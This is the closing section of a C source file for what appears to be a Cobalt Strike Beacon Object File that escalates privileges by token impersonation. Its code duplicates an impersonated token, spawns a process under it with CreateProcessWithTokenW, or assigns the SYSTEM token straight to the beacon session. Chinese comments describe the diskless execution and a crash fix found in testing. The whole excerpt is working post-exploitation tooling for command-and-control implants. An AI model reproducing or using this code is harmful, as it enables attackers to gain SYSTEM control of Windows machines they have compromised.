                                                      NULL, cmd, 0, NULL, NULL, &si, &pi);
                if (ok) {
                    BeaconPrintf(CALLBACK_OUTPUT, "spawned pid=%lu under impersonated token\n", pi.dwProcessId);
                    KERNEL32$CloseHandle(pi.hProcess);
                    KERNEL32$CloseHandle(pi.hThread);
                } else {
                    BeaconPrintf(CALLBACK_ERROR, "CreateProcessWithTokenW failed (%lu)\n", KERNEL32$GetLastError());
                }
            } else {
                // 不落地执行：直接把 SYSTEM 令牌塞给 beacon 会话
                ok = BeaconUseToken(hPrim);
                if (mode == 0)
                    BeaconPrintf(ok ? CALLBACK_OUTPUT : CALLBACK_ERROR,
                                 "BeaconUseToken -> %s\n",
                                 ok ? "SELF (mode 0 selftest: own token, NOT SYSTEM)" : "failed");
                else
                    BeaconPrintf(ok ? CALLBACK_OUTPUT : CALLBACK_ERROR,
                                 "BeaconUseToken -> %s\n",
                                 ok ? "SYSTEM (check whoami / priv)" : "failed");
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "DuplicateTokenEx failed (%lu)\n", KERNEL32$GetLastError());
        }
    } else {
        BeaconPrintf(CALLBACK_ERROR, "OpenProcessToken failed (%lu)\n", KERNEL32$GetLastError());
    }

    KERNEL32$RevertToSelf();
    if (hImp)  KERNEL32$CloseHandle(hImp);
    if (hPrim) KERNEL32$CloseHandle(hPrim);
    /* mode 0 的 SelfTestThread 还在 BOF 映像里 Sleep(500)；go() 返回后信标会释放 BOF 内存，
       线程再返回就踩释放掉的代码 → 进程 0xC0000005（实测：selftest 输出完之后 beacon 掉线）。
       所以必须先等它自己退出再返回。 */
    if (hSelfThread) {
        KERNEL32$WaitForSingleObject(hSelfThread, 5000);
        KERNEL32$CloseHandle(hSelfThread);
    }
    KERNEL32$CloseHandle(g_pipe);
}
